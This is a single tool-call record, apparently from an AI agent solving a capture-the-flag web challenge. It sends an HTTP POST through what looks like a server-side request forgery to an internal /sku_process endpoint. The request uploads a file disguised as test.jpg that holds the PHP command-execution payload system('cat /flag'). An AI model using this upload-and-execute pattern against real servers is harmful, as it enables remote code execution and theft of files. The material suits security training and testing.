# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, observe if /sku_process accepts multipart file upload with different field names or returns processed file content/flag","directly_call_identifier":"internal_api_process_multipart_upload","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"------WebKitFormBoundary7MA4YWxkTrZu0gW\nContent-Disposition: form-data; name=\"file\"; filename=\"test.jpg\"\nContent-Type: image/jpeg\n\n\u003c?php system('cat /flag'); ?\u003e\n------WebKitFormBoundary7MA4YWxkTrZu0gW--","headers":"Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW","method":"POST","post-params":"url=http://127.0.0.1:4455/sku_process","show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

